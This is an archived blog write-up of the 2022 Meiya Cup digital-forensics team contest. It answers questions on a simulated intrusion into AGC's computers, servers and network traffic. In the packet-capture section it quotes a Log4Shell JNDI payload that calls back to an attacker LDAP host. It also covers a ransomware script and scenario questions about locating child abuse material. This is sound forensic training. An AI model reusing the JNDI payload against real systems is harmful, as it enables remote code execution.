---
title: 2022年美亚杯团体赛
author: w3nx1z1
blog_name: w3nx1z1
blog_url: https://w3nx1z1.github.io/
source_url: https://w3nx1z1.github.io/posts/ea4578f2.html
published_at: '2023-10-29'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- w3nx1z1
summary: 2022年美亚杯团体赛AGC计算机31.[单选题] 分析AGC-CS计算机 (Computer) 里最初的作業系統 (Windows) ，它的实際安装时间是什么? (以时区UTC+8回答) (3分) A. 2022-09-26
  14:35:17 B. 2022-09-26 21:35:17 C. 2022-09-27...
license: 版权归原作者所有
content_hash: sha256:a71ab6b6209c89f3a8996a783a369e6b4fccd36d0eeec6b81cbcfa8265170c83
---

> **原文标题**：2022年美亚杯团体赛
> **作者 / 博客**：w3nx1z1（[w3nx1z1](https://w3nx1z1.github.io/)）
> **原文链接**：<https://w3nx1z1.github.io/posts/ea4578f2.html>
> **发布日期**：2023-10-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## AGC计算机

### 31.

```
[单选题] 分析AGC-CS计算机 (Computer) 里最初的作業系統 (Windows) ，它的实際安装时间是什么? (以时区UTC+8回答) (3分)
A. 2022-09-26 14:35:17
B. 2022-09-26 21:35:17
C. 2022-09-27 05:35:17
D. 2022-10-05 03:52:15
E. 2022-10-05 11:52:15
```

```
D
```

![image-20231029161714704](./images/01.webp)

### 32

```
[单选题] AGC-CS计算机里的 ‘Acrobat DC’ 软件的安装时间是? (以时区UTC+8回答) (如答案为 2022-12-29 16:01:59，需回答 20221229160159) (1分)
A. 2022-09-28 19:01:40
B. 2022-09-28 07:18:33
C. 2022-08-30 19:01:40
D. 2022-08-30 07:18:33
```

```
A
```

![image-20231029183709043](./images/02.png)

火眼只能分析出第二个安装时间 但是不是选项 取证大师能分析出两个 选和选项差不多的第一个时间

### 33

```
[单选题]AGC-CS计算机里的用户 'Carson' 链接了一个网络磁盘机 (Network Drive)，在下列哪一个档案有相关资料? (2分)
A. \Users\Carson\NTUSER.DAT

B. \Users\admin\NTUSER.DAT

C. \Windows\System32\config\SYSTEM

D. \Windows\System32\config\SOFTWARE

E. \Windows\System32\config\SECURITY
```

```
A
```

根据34题 得知这个网络磁盘机是通过ip地址连接的 直接找ip 在跳转源文件就找到了

![image-20231029190348751](./images/03.webp)

![image-20231029190830635](./images/04.webp)

### 34

```
 [单选题] 承上题，用户 ‘Carson’ 连接的网络磁盘机的IP地址是什么? (1分)
A. \192.168.182.134
B. \192.168.182.134\photo
C. \192.168.182.134\share
D. \192.168.182.134\AGC
E. \192.168.182.134\AGC photo
```

接上题

```
C
```

### 35

```
[填空题] 分析计算机里的电邮数据，当中包含嫌疑人王景浩可能的居住地址，请回答他住址的楼层 (以阿拉伯数字回答) (1分)
```

```
45
```

在邮件附件的账单中 找到一个地址

![image-20231029191313442](./images/05.webp)

### 36

```
[填空题] 承上题，王景浩使用的信用卡号码最后四位数字是? (1分)
```

```
6717
```

在邮件中找到一张信用卡照片

![image-20231029191554938](./images/06.webp)

### 37

```
[填空题] AGC-CS计算机用户 ‘Carson’ 曾经收到一个电邮并通过里面的链结下载了一个可疑的 ‘Word’ 文件，那个档案的档案名是什么? (不要输入 ‘.’，以大写英文及阿拉伯数字回答。如 Cat10.jpg，需回答CAT10JPG) (1分)
```

```
KEFMUONDOCX
```

在收件箱中找到下载地址 尝试访问 但是无法访问QAQ

![image-20231029193908164](./images/07.webp)

既然是下载的 那应该在用户的Download文件夹下 应该能找到一些东西

在文件分析中 找word文档 找到一个在download文件夹下的文件

![image-20231029194630321](./images/08.webp)

### 38

```
[单选题] 承上题，分析该 ‘Word’ 文件，它的可能用途是? (3分)
A. 访问一个网站
B. 记录键盘操作
C. 把档案加密
D. 改变桌面壁纸
E. 关闭计算机
```

```
A
```

接上题 发现是一个可疑文件 放到云沙箱里面看一下

![image-20231029195242723](./images/09.webp)

bcde选项的行为都没找到 看到一个和a选项很相关的行为

![image-20231029195343332](./images/10.webp)

### 39

```
[单选题] AGC-CS计算机里有一个名为 ‘admin’ 的用户，它是在何时被建立的? (以时区UTC+8回答) (1分)
A. 2022-09-28
B. 2022-09-29
C. 2022-09-30
D. 2022-10-01
E. 以上皆非
```

```
B
```

直接翻日志 在日志分析——安全——账户管理中

![image-20231029200259035](./images/11.webp)

### 40

```
[填空题] 黑客第一次采用用户 ‘admin’ 通过远程桌面协议 (Remote Desktop Protocol - RDP) 登录了AGC-CS计算机的时间是? (以时区UTC+8回答) (如答案为 2022-12-29 16:01:59，需回答 20221229160159) (2分)
```

```
20220929204102
```

用户要在创建之后才能登陆 由上题 admin在`2022-09-29 20:41:02`才被创建成功 找到登陆/注销日志 发现在创建之后 就使用显示凭据登录了

![image-20231029204150657](./images/12.webp)

在账户登陆中 也可以看到 同时在网络地址中 也能看到登陆的ip并不是本地ip 也能证实是通过远程桌面协议登陆的

![image-20231029204714875](./images/13.webp)

### 41

```
[填空题] 黑客入侵AGC-CS计算机后下载了一个扫描端口 (Port Scanning) 的软件，这软件的真正名称是? (以大写英文及阿拉伯数字回答) (3分)
```

```
PUTTY
```

在安装软件里面找在admin账户创建之后下载安装的软件 只有这一个软件 经过download文件夹下载的

![image-20231029205804575](./images/14.webp)

或者直接在浏览器下载记录中查看 时间也符合

![image-20231029205904520](./images/15.webp)

搜一下这个软件能否进行端口扫描

![image-20231029205952432](./images/16.webp)

### 42

```
[填空题] 承上题，黑客采用上述软件取得一些计算机的IP地址及媒体访问控制地址 (‘Media Access Control’ Address - MAC Address) 并存到一个名为 ‘ip.txt’ 的档案。 当中 ‘192.168.182.130’ 计算机的MAC地址是什么? (不要输入 ‘：’ 或 ‘-’ ，以大写英文及阿拉伯数字回答) (3分)
```

```
9061AEC09045
```

找到这个ip.txt 但是已经被删了 但是我们已经知道了 黑客就是王景浩 因此这个ip.txt也会传到王景浩的电脑中 在分析王景浩的电脑 找到ip.txt

![image-20231029212639655](./images/17.webp)

### 43

```
[填空题] AGC-CS计算机里的一个跳转列表 (Jumplist) 显示了用户 ‘admin’ 曾经采用记事本 (Notepad) 打开了一个文字档案，这个文字档的SHA-256哈希值是什么? (以大写英文及阿拉伯数字回答) (3分)
```

```
320A98F6519748D16B8870EF4D8A606D656C5A09CF2F660AA35EBF6495824CB1
```

在最近访问的文档中 可以看到 使用notepad打开 且用户是admin的文档只有ip.txt

![image-20231029211800054](./images/18.webp)

### 44

```
[单选题] 黑客除了通过 ‘RDP’ 外，还采用什么软件远端控制 (Remote Control) AGC-CS计算机? (1分)
A. VNC
B. Teamviewer
C. Anydesk
D. Splashtop Business Access
E. RemotePC
```

```
B
```

在AGC的电脑中可以看到很多Teamviewer的痕迹

## AGC服务器

服务器是三个软raid 直接全部挂载分析不出东西 详细说一下重组的过程 分为两种方法：UFS和取证大师

### UFS

首先在UFS中打开三个镜像

![image-20231107151033766](./images/19.webp)

全部打开后 就可以看到 已经识别组出原来的磁盘镜像`agc:0`

![image-20231107151352502](./images/20.webp)

下面直接进行导出即可

![image-20231107151517284](./images/21.webp)

![image-20231107151526570](./images/22.webp)

![image-20231107151803656](./images/23.webp)

### 取证大师

先创建一个案例 添加三个镜像

![image-20231107155124484](./images/24.webp)

自动识别出动态磁盘 勾选确定进行解析

看到已经解析出raid重组后的盘来了

![image-20231107155311504](./images/25.png)

右键扫描磁盘结构

![image-20231107160040217](./images/26.webp)

在制作镜像文件就行

### 45

```
[填空题] AGC_Server里LVM (Logical Volume Management 逻辑卷轴管理) 的 VG (Volume Group 卷组) ‘pve’ 共有多少PE (Physical Extent 物理块) ? (以阿拉伯数字回答) (1分)
```

```
114147
```

制作好之后 使用美亚的仿真软件 仿真起服务器

![image-20231107160251058](./images/27.webp)

登root 查ip 但是发现没有ens33 重新配置网卡

```
cd  /etc/network
cat interfaces
```

将上面改为下面的配置

![image-20231107161439843](./images/28.webp)

![image-20231107161447037](./images/29.webp)

```
systemctl restart networking
ifconfig
```

发现有ip了

![image-20231107161527610](./images/30.png)

连xshell

![image-20231107161707613](./images/31.png)

下面就可以做题了

```
vgdisplay
```

![image-20231107161803023](./images/32.png)

### 46

```
[填空题] AGC_Server里LVM 的 LV(邏輯卷)“pve-data” 使用了多少百分比的空間? (不用填寫 ‘%’，以阿拉伯数字回答) (3分)
```

```
2
```

```
df -h
```

![image-20231107161953776](./images/33.png)

### 47

```
[多选题] AGC_Server里的 ‘Proxmox’ 虚拟化环境 (Virtual Environment - VE) 有哪一个用户? (2分)
A. root
B. VM_admin
C. sysadmin
D. acl
E. tss
```

```
AC
```

![image-20231107162634130](./images/34.png)

要使用https协议进行登陆网页 访问`192.168.70.132:8006`

![image-20231107162859381](./images/35.webp)

### 48

```
[填空题] 分析 ‘VM’ (虚拟机) 编号 ‘111’ AGC网站的网页服务器日志，当中记录了黑客曾向该服务器发出多少次與远程代码執行 (Remote Code Execution) 的网络攻击？ (以阿拉伯数字回答) (2分)
```

```
17
```

UFS导出111的镜像需要会员 使用上面提到的网站仿真起虚拟机 但是不知道root密码

![image-20231107170944899](./images/36.webp)

直接在UFS上手撸 查看`/etc/nginx/conf.d/agcom.shop.conf`网站配置文件 找到访问失败成功记录文件

![image-20231107171107988](./images/37.png)

没找到东西 但是在同目录下有很多其他日志

![image-20231107171346799](./images/38.webp)

在里面找shell出现的次数 发现是17次

![image-20231107171931469](./images/39.webp)

### 49

```
[单选题] 哪一个IP地址尝试登录’VM’ (虚拟机) 编号 ‘111’ 失败次数最多? (1分)
A. 38.242.130.207
B. 218.92.0.206
C. 43.142.93.22
D. 121.202.141.105
E. 61.238.217.108
```

```
A
```

在/var/log/btmp.1和/var/log/btmp中进行翻找 发现`38.242.130.207`出现的次数更多

### 50

```
[填空题] 黑客在入侵 ‘VM’ 编号 ‘111’ 后，打算涂改AGC公司的网页，黑客在传送相关档案时所用的端口 (Port) 是什么? (以阿拉伯数字回答) (3分)
```

```
22
```

在`/usr/AGC/folder`中找到黑客就是王景浩上传的文件 index.html中的内容确实表示王景浩篡改了网页

![image-20231107174424838](./images/40.webp)

在王景浩的电脑中也发现了它使用scp向AGC服务器中传文件的命令行记录

![image-20231107174615840](./images/41.webp)

scp默认使用的端口也是22

### 51

```
[多选题] 根据 ‘VM’ 编号 ‘111’ 里的网页服务器 (Web Server) 的设定，访客可从下列哪个网页地址访问这个服务器? (2分)
A. localhost
B. www.ag.com.shop
C. www.agcom.shop
D. agcom.shop
E. www.agcom.com
```

```
DE
```

还是查看配置文件

![image-20231107174719274](./images/42.png)

### 52

```
[填空题] 黑客曾入侵 ‘VM’ 编号 ‘111’ 里的电邮系统 ‘Xeams’，他登录的时间是? (以unix时间戳回答，格式如:1665049779010) (2分)
```

```
1665049779010
```

由王景浩部分可知 其电脑的ip是`61.238.217.108` 在server1中翻找 发现`/$/opt/Xeams/AuditLogs`下是Xeatm电邮系统的日志文件 找到王景浩电脑ip的登陆日志

![image-20231107183452280](./images/43.png)

### 53

```
[单选题] 黑客在入侵后盗用AGC员工电邮户口及冒充AGC员工回复了电邮给客户，发出这封电邮的操作系统 (Operating System) 及电邮软件 (Mail Agent) 是什么? (2分)
A. Mac OS X 10.15 rv:102.0 Thunderbird/102.3.0
B. Mac OS X 10.15 rv:102.0 Thunderbird/91.13.1
C. Mac OS X 10.11 rv:91.0 Thunderbird/91.13.1
D. Mac OS X 10.11 rv:60.0 Thunderbird/60.9.1
E. Windows 10 Pro Outlook 2016
```

```
D
```

由52题得知王景浩入侵电邮系统的时间 是在`2022-10-06 17:49:39`

![image-20231107183914743](./images/44.webp)

那我们找发送邮件记录的时间也应当在10月6号17:49:39之后 在`/$/opt/Xeams/GoodEmails`中找到发送邮件的记录 在这四封邮件中进行寻找

![image-20231107210420150](./images/45.webp)

应该是这封了 伪造邮件骗取钱财 在user-agent中找到信息

![image-20231107210718828](./images/46.png)

### 54

```
[单选题] 黑客在 ‘Proxmox’ 里留下了一个被加密了的程序 (Program)，在解密后它的SHA-256哈希值 (Hash Value) 是什么? (2分)
A. C89D7A… …8C4E76
B. C7141F… …64BF65
C. E9433E… …1A5134
D. 45CE1C… …79BD4A
E. 0ACAA5… …AB7ECE
```

```
0acaa5332a0d035b6f90b12836b6fa84c45af5c76a7bda6f0c6bec77b3ab7ece
```

先是下载了三个文件 再将其合并为`base.py` 再将base.py解base 在重命名 然后使用python运行了这个程序 之后将这两个文件都删除了 但是1 2 3 三个文件没有删除 我们还是可以进行恢复的

![image-20231107213127127](./images/47.webp)

在`/$/srv/samba/share/AGC photo`(通过看命令行进目录的记录)文件夹下我们可以找到这三个文件 导出 进行恢复

![image-20231108091108935](./images/48.webp)

![image-20231108091124678](./images/49.webp)

### 55

```
[填空题] 承上题，分析程序代码 (Program Code)，上述程序的档案名应该是什么? (不要输入 ‘.’，以大写英文及阿拉伯数字回答。如 Cat10.jpg，需回答CAT10JPG) (3分)
```

```
RANSOMWAREVERFINALV2PY
```

![image-20231108090442771](./images/50.webp)

### 56

```
[单选题] 于虚拟机 ‘VM’ 编号 ‘111’ 里的档案 ‘\srv\samba\share\AGCphoto\DSC01139.JPG’ ，照片中出现的街道名称是? (2分)
A. 河背街
B. 沙咀道
C. 众安街
D. 香车街
E. 川龙街
```

```
C
```

上题提到的加密脚本 后面被注释的部分就是解密脚本

![image-20231108092136998](./images/51.webp)

在`/$/srv/samba/share/AGC photo`找到被加密的图片 在`/$/tmp`找到密钥文件 `thekey.key` 应该仿真起来 在虚拟机中直接运行就行

![image-20231108093250713](./images/52.webp)

## AGC流媒体服务器

### 2

```
[填空题] 就AGC集团网络的流媒体服务器 (Media Server)，有多少个本地用户曾经成功登录过? (以阿拉伯数字回答) (1分)
```

```
3
```

![image-20231105125509127](./images/53.png)

也可以用命令

```
sudo last
```

### 3

```
[填空题] 就AGC集团网络的流媒体服务器，有多少个本地用户曾经成功用 ‘ssh’ (Secure Shell)登录过? (以阿拉伯数字回答) (2分)
```

```
3
```

一共是3个ip

![image-20231105130019406](./images/54.webp)

也可以用命令

```
lastlog
```

### 4

```
[填空题] 就上述的本地用户，成功通过 ‘ssh’ 登录过该流媒体服务器多少次? (以阿拉伯数字回答) (3分)
```

```
12
```

还是上面那张图 一共是12次

### 5

```
[单选题] 试找找记录失败的登录尝试信息. 有以下哪一个名称曾尝试用 ‘ssh:notty’ 登录该流媒体服务器? (2分)
A. iamhacker
B. hacking
C. hack
D. hacker
E. 以上皆非
```

```
C
```

[认识和分析日志文件](https://blog.csdn.net/weixin_45362982/article/details/103310459?ops_request_misc=%257B%2522request%255Fid%2522%253A%2522169916107316800188544660%2522%252C%2522scm%2522%253A%252220140713.130102334..%2522%257D&request_id=169916107316800188544660&biz_id=0&utm_medium=distribute.pc_search_result.none-task-blog-2~all~sobaiduend~default-1-103310459-null-null.142%5Ev96%5Epc_search_result_base9&utm_term=btmp%E6%98%AF%E4%BB%80%E4%B9%88&spm=1018.2226.3001.4187)

```
使用 /var/log/btmp文件查看暴力破解系统的用户 /var/log/btmp文件是记录错误登录系统的日志 如果发现/var/log/btmp日志文件比较大，大于1M，就算大了，就说明很多人在暴力破解ssh服务，此日志需要使用lastb程序查看
/var/log/wtmp文件的作用 /var/log/wtmp也是一个二进制文件，记录每个用户的登录次数和持续时间等信息。
```

我们在备份日志文件中找到`btmp`日志 就可以查看登录失败的人

![image-20231105131638497](./images/55.png)

也可以使用命令

```
lastb -f /home/btmp
```

### 6

```
[填空题] 就该流媒体服务器的本地用户, 有一个用户名是 ‘S’ 开头的, 该用户的姓氏是什么? (以大写英文回答) (3分)
```

```
LI
```

直接进行仿真 这里在仿真的时候要将5个盘全部挂上 不然后面找media的时候会找不到 选择重置密码即可登陆peter和user1的账户时显示需要重置密码 并且密码的长度必须大于8不能是弱密码 那就随便编一个稍微复杂点的密码 `96315001` 登陆成功

![image-20231105155929072](./images/56.webp)

我们从AGC集团调查报告中 可以获取一点信息

![image-20231105160837706](./images/57.webp)

先连xshell 连的时候直接连root用户就行 密码已经重置为123456了

![image-20231106194241784](./images/58.png)

上面的调查报告中提到 有`lsblk`和`zpool status` 检查一下 都没有问题

![image-20231106194423818](./images/59.png)

```
lsblk命令的英文是“list block”，即用于列出所有可用块设备的信息，而且还能显示他们之间的依赖关系，但是它不会列出RAM盘的信息。块设备有硬盘，闪存盘，CD-ROM等等。lsblk命令包含在util-linux-ng包中，现在该包改名为util-linux。
```

![image-20231106194439043](./images/60.png)

```
"zpool status"是一个命令行指令，用于检查ZFS存储池的状态。它可以显示存储池的健康状态、错误信息、磁盘状态等信息。如果存储池处于DEGRADED状态，它还可以提供一些修复建议。可以使用不同的选项来获取更详细的信息，例如“-v”选项可以列出带有详细说明的完成错误列表，“-T”选项可以显示时间戳
最后一行errors:No known data errors就是现在服务器中的硬件没有出现问题的
```

连上xftp 还是看一下/www文件夹 发现是个wordpress的网站 看一下数据库 这玩意好像没密码 直接进去了

```
mysql
show databases
show columns from wp_users
select * from wp_users
```

![image-20231106202812883](./images/61.webp)

可以看到sammy的姓氏是LI

### 7

```
[多选题] 该流媒体服务器是有使用Docker容器 (Docker Container) 的，当中包含以下哪个Docker镜像 (Docker Image) ? (3分)
A. apache2
B. ubuntu
C. centos
D. nginx
E. hello-world
F. 以上皆非
```

```
BCDE
```

![image-20231105130919852](./images/62.webp)

也可以使用命令

```
docker images
```

![image-20231106203131203](./images/63.png)

### 8

```
[单选题] 就上述的Docker镜像，哪一个镜像在系统上运行中? (2分)
A. apache2
B. ubuntu
C. centos
D. nginx
E. hello-world
F. 以上皆非
```

```
D
```

```
docker ps -a(查看所有正在运行和运行过的镜像)
```

![image-20231106203325294](./images/64.webp)

下面说一下docker一把梭

```
## 先查看是否有docker-compose，有docker-compose起docker-compose即可
docker-compose
docker-compose up -d  # 在后台启动服务
docker-compose ps   # 查看启动的服
docker-compose stop #停止服务
docker-compose stop && docker-compose rm && docker-compose down
## 无docker-compose，手工单独起docker 优先使用历史记录中的命令
systemctl start docker 运行docker
docker version 查看docker版本
docker info 显示Docker 系统信息，包括镜像和容器数
uname –r 检查内核版本
 /etc/docker/daemon.json Docker配置
docker images或docker image ls（manage images） 列出所有镜像
docker image ls --no-trunc 不截断IMAGE ID
docker ps 列出所有运行中的容
docker ps -a 列出所有容器
docker start|stop|restart 启动、停止和重启一个或多个指定容器
docker run 镜像名称/id
docker run -d 镜像名称/id 后台运行
docker run -it 镜像名称/id /bin/bash 加载shell
docker run -P 随机端口映射
docker run -p 指定端口映射
--name= "my-worpress" 为容器指定一个名称
--net="bridge" 指定容器的网络连接类型
--link=[] 添加链接到另一个容器
--volume ,-v 绑定一个卷
-v ~/nginx/conf.d:/etc/nginx/conf.d -v ~/nginx/nginx.conf:/etc/nginx/nginx.conf 宿主机绝对路径：容器内绝对路径
docker kill 杀死一个或多个指定容器进程
docker top 查看一个正在运行容器进程，支持 ps 命令参数
docker inspect检查镜像或者容器的参数
docker pause 暂停某一容器的所有进程
docker exec -it containerID /bin/bash 进入docker容器
docker logs 查看容器日志
docker cp 容器ID:文件路径 宿主机目录      从容器中拷贝指定文件或者目录到宿主机中
docker diff 检查容器里文件结构的更改
docker history nginx
docker ps -a --no-trunc

/var/lib/docker/container/id/id-json.log 日志
--link 在hosts文件增加映射 容器名称 id 对应ip

docker run -d -p 8080:80 nginx
-p: 指定端口映射，格式为：主机(宿主)端口:容器端口
–volume , -v: 绑定一个数据卷
-d: 后台运行容器，并返回容器ID；
–name=“redis”: 为容器指定一个名称；
-e username=“ritchie”: 设置环境变量；
-m :设置容器使用内存最大值；

数据卷容器
多容器共享数据卷
docker run -id --name db_data -v /db_data centos:7 创建数据卷容器
docker run -id --name db1 --volumes-from db_data centos:7 挂载
docker run -id --name db2 --volumes-from db_data centos:7 挂载
导入导出
镜像 docker save docker load
容器 docker export docker import （镜像）docker run 来运行
网络
--net=bridge 默认 桥接NAT
--net=host 和主机共享
--net=none
--net=container=NAME or id 指定共享容器网络
--net=my_net 自定义网络

## 实在部署可视化管理工具portainer
部署portainer（离线）
docker save portain-ce:latest -o portainer.tar
docker load -i portainer.tar
docker run -d -p 9000:9000 --name=portainer --restart=always -v /var/run/docker.sock:/var/run/docker.sock -v portainer_data:/data portainer-ce:latest

部署portainer（在线）
docker pull portainer/portainer-ce
docker volume create portainer_data
docker run -d -p 8000:8000 -p 9000:9000 --name=portainer --restart=always -v /var/run/docker.sock:/var/run/docker.sock -v portainer_data:/data portainer/portainer-ce

### 新版宝塔也支持docker管理了，但是会破坏一部分环境，遇到疑难问题时可尝试
centos：
yum install -y wget && wget -O install.sh http://download.bt.cn/install/install_6.0.sh && sh install.sh ed8484bec
ubuntu：
wget -O install.sh http://download.bt.cn/install/install-ubuntu_6.0.sh && sudo bash install.sh ed8484bec
```

### 9

```
[多选题] 该流媒体服务器是使用 ‘WordPress’ 建站 (Create Website) 的， 就 ‘比特币’ 标题， 有以下的电子邮箱地址曾经留有评论? (2分)
A. cn.wordpress.org
B. root58462@mail.qq.com
C. hi456@163.com
D. root@163.com
E. user1@localhost.net
F. 以上皆非
```

```
CD
```

查看服务器的历史命令可以得知 wordpress这个网站主要是由sammy搭建的 还有很多搭建时的命令

![image-20231106204617891](./images/65.webp)

mysql apache2服务都用了 检查一下服务是不是都正常开启的

```
systemctl status apache2
systemctl status mysqld
```

![image-20231106210453841](./images/66.webp)

刚刚通过xftp也看到了网站的根目录在/www/wordpress下 直接访问`192.168.70.131/wordpress`

![image-20231106211545088](./images/67.webp)

访问比特币这个网页

![image-20231106211606257](./images/68.webp)

网页打不开 因为给又分配了一个url

![image-20231106211908315](./images/69.webp)

改回去就行

![image-20231106212006545](./images/70.webp)

但是我们是看不到邮件的 还是翻数据库

![image-20231106212254252](./images/71.webp)

### 10

```
[单选题] 该流媒体服务器里其中一个本地用户是有使用 ‘calendar’ 日历工具的, 日历内曾经提及以下哪个网站? (3分)
A. https://weibo.com
B. http://www.baidu.com
C. https://www.douyin.com
D. https://youku.com
E. https://www.binance.com
F. 以上皆非
```

```
E
```

使用user用户登陆服务器 查看calendar 翻一翻 在2022年12月找到一个虚拟交易网的记录

![image-20231107104405330](./images/72.webp)

### 11

```
[单选题] 该流媒体服务器里是有使用磁盘阵列 (RAID) 的, 该设备是使用哪一个 RAID 级别? (请选择最合适的答案) (1分)
A. RAID 0
B. RAIDz2
C. RAIDz3
D. RAID 10
E. RAID 5
F. 以上皆非
```

```
D
```

使用上面提到的`zpool status`命令看一下储存池的状态

![image-20231107105711821](./images/73.webp)

里面提到mirror-0和mirror-1 看起来很像raid10的模式

![image-20231107110508083](./images/74.webp)

[raid磁盘阵列是什么](https://zhuanlan.zhihu.com/p/51170719)

### 12

```
[单选题] 该基本镜像存储池 (Basic Storage Pool) 里储存了一些视频档案, 请找出一段儿童色情影片, 该档案的最后修改时间是什么月份? (2分)
A. Jun
B. Jul
C. Aug
D. Sep
E. Oct
F. 以上皆非
```

```
D
```

在根目录下找到一个`media0`文件夹 进去之后找到一个`迷住了_幼_迷住.mp4`视频 就是目标影片 在xftp中能看到最后修改时间是9月

![image-20231107111432001](./images/75.webp)

![image-20231107111424701](./images/76.webp)

### 13

```
[填空题] 承上题，拥有该段儿童色情影片的用户名称是什么? (不要输入符号，以大写英文及阿拉伯数字回答) (1分)
```

```
ROOT
```

接上题

### 14

```
[填空题] 就AGC集团网络的流媒体服务器，曾经有用户搜索过有关于儿童色情影片的资料而得到搜索结果，该用户所输入的网址是什么? (不要输入符号，以大写英文及阿拉伯数字回答，如 https://web3.com，需回答 HTTPSWEB3COM) (2分)
```

```
HTTPSBITLY3XYI8B5
```

由上题 得知儿童色情影片的拥有者是root 在查看root用户的历史命令时看到这样一条

```
curl -i -o link.html https://bit.ly/3xyi8b5
这段命令的作用是使用curl工具从https://bit.ly/3xyi8b5下载文件，并将服务器的响应头信息输出到终端。其中，-i选项表示输出响应头信息，-o选项表示将下载的文件保存为link.html
```

找一下link.html 发现`/home/peter/link.html`

```
find / -name link.html
```

![image-20231107112709965](./images/77.png)

访问一下 通过这个`moved here` 会直接跳转到`儿童色情`的搜索栏中

![image-20231107112836146](./images/78.webp)

再将上面的内容解一下url编码 发现`儿童色情`关键词 说明就是从`https://bit.ly/3xyi8b5`网站下载的

![image-20231107113025657](./images/79.webp)

### 15

```
[填空题] 该基本镜像存储池 (pool) 有一个快照 (Snapshot)，快照的名称是什么? (不要输入符号，以大写英文及阿拉伯数字回答，如 media/mediapool@abc123，需回答MEDIAMEDIAPOOLABC123) (1分)
```

```
MEDIASTORAGE@VERESION1
```

[ZFS文件系统介绍](https://www.cnblogs.com/zhangguosheng1121/p/13389051.html)

使用命令

```
zfs list -t snapshot
```

![image-20231107113805347](./images/80.png)

### 16

```
[填空题] 就上述所找到的基本镜像存储池快照 (Snapshot)，它储存了多少个档案? (以阿拉伯数字回答) (1分)
```

```
24
```

找到了快照文件 直接翻在`/media0/mediastorage`中

![image-20231107140330654](./images/81.webp)

## AGC流量包

### 21

```
[单选题] 分析IP地址61.238.217.108向AGC服务器10.0.66.184发送的第一个 ‘GET’ 指令，它请求的统一资源定位系统 (Uniform Resource Locator - URL) 是什么? (1分)
A. http://155.137.195.111:8080
B. http://www.w3.org/2003/05/soap-envelope
C. http://61.238.217.108:8000
D. 以上皆非
```

```
A
```

找到61.238.217.108发送的第一个get指令

![image-20231106142443955](./images/82.webp)

追踪tcp流

![image-20231106142608226](./images/83.webp)

### 22

```
[单选题] IP地址61.238.217.108曾经向AGC服务器10.0.66.184发送 ‘POST’ 指令，它在 ‘HTML Form’ 项目的 ‘uname’ 栏所输入的字符串是什么? (1分)
A. root
B. ${jndi:ldap://61.238.217.108:1389/a}
C. application/x-www-form-urlencoded
D. password
```

```
B
```

直接向下翻找 找到第11个流 是攻击机向服务器发送的post指令 找到传入的uname参数的值 进行url解码

![image-20231106142803413](./images/84.webp)

![image-20231106142840573](./images/85.webp)

```
${jndi:ldap://61.238.217.108:1389/a}
```

### 23

```
[单选题] AGC服务器10.0.66.184收到IP地址61.238.217.108的 ‘POST’ 指令后，它执行了哪些行动? (2分)
A. 使用端口46858连接IP地址61.238.217.108的LDAP服务器的指定端口
B. 于IP地址61.238.217.108下载了Exploit.class
C. 使用端口49264连接IP地址61.238.217.108发送同步要求
D. 以上皆是
```

```
D
```

传入post指令是第11个流 我们继续向下翻找 第13个流是于IP地址61.238.217.108下载了Exploit.class

![image-20231106143216426](./images/86.webp)

第12个流是使用端口46858连接IP地址61.238.217.108的LDAP服务器的1389端口

![image-20231106143339769](./images/87.webp)

第14个流是使用端口49264连接IP地址61.238.217.108发送同步要求 可以看到攻击机通过连接服务器 在其上进行命令行执行

![image-20231106143430174](./images/88.webp)

### 24

```
[填空题] 在上述行动后，IP地址61.238.217.108利用哪个端口 (Port) 向AGC服务器10.0.66.184发出指令? (以阿拉伯数字回答) (1分)
```

```
9001
```

接上题

### 25

```
[多选题] AGC服务器10.0.66.184里有一个AGC目录 (Directory)，它的子目录 (Sub Directory) 包含以下哪一个? (2分)
A. Accounting
B. Picture
C. Staff
D. Sambashare
E. Retail
```

```
ACE
```

![image-20231106144124903](./images/89.webp)

### 26

```
[多选题] 入侵者迸入AGC服务器10.0.66.184后，他成功执行以下哪些指令? (2分)
A. 檢视了readme.txt内容
B. 删除了三个档案
C. 删除了一个目录 (Directory)
D. 替档案改名
E. 建立了两个txt档案
```

```
DE
```

还是在第14个流中

![image-20231106144240170](./images/90.webp)

![image-20231106144308867](./images/91.webp)

### 27

```
[单选题] 入侵者曾经传送一个档案到AGC服务器10.0.66.184并将它改名 (Rename)，这个档案的原来名称是什么？ (1分)
A. cGhvdG9zT0Zyb2NreQ==
B. Finanical.xls
C. readme.txt
D. anonymous
```

```
A
```

接上题

### 28

```
[单选题] 承上题，该档案原档的建立日期是什么? (2分)
A. 2022-10-21 08:10:30 (UTC+0)
B. 2022-10-21 16:19:39 (UTC+0)
C. 2022-10-22 08:10:30 (UTC+0)
D. 2022-10-22 14:22:06 (UTC+0)
E. 2022-10-22 16:19:39(UTC+0)
```

```
C
```

![image-20231106144343927](./images/92.webp)

### 29

```
[单选题] 承上题，该档案的SHA-256哈希值是什么? (3分)
A. a6eef1… …27364c
B. 54785c… …fe86f0
C. 961f2b… …647d55
D. a00e6c… …d0eaab
E. 以上皆非
```

```
B
```

由上题我们可以看到这是用ftp协议传输的文件 我们选择导出对象——FTP-DATA 将下载的文件导出

![image-20231106144438454](./images/93.webp)

计算哈希值

![image-20231106144643573](./images/94.webp)

## 王景浩计算机

### 30

```
[多选题] 通过取证调查结果迸行分析 (包括但不限于以上问题及情节)，以下哪项关于王景浩的推断是正确的? (5分)

A. 曾经采用他的计算机入侵AGC集团网络

B. 传播儿童色情物品

C. 于AGC集团取得大量客户资料

D. 通过VPN取得Rooney家里的IP地址

E. 企图更改AGC集团的网页
```

```
ACDE
```

### 57

```
[单选题] 王景浩的计算机使用什么文件系统 (File System) ? (1分)
A. exFAT
B. APFS
C. HFS
D. HFS+
```

```
D
```

![image-20231030160752112](./images/95.webp)

### 58

```
[单选题] 王景浩计算机的操作系统 (Operating System) 版本是什么? (1分)

A. 10.4.11

B. 10.9.5

C. 10.10.5

D. 10.11.6
```

```
D
```

![image-20231029214523992](./images/96.webp)

### 59

```
[填空题] 王景浩的计算机当前有多少个用户 (包括访客 'Guest' )? (以阿拉伯数字回答) (1分)
```

```
6
```

最后一个被删除了 所以还剩下6个

![image-20231030160913453](./images/97.webp)

### 60

```
[填空题] 王景浩的计算机里有一个用户被删除，被删除的用户名称是什么? (以大写英文回答) (1分)
```

```
BROTHER
```

接上题

### 61

```
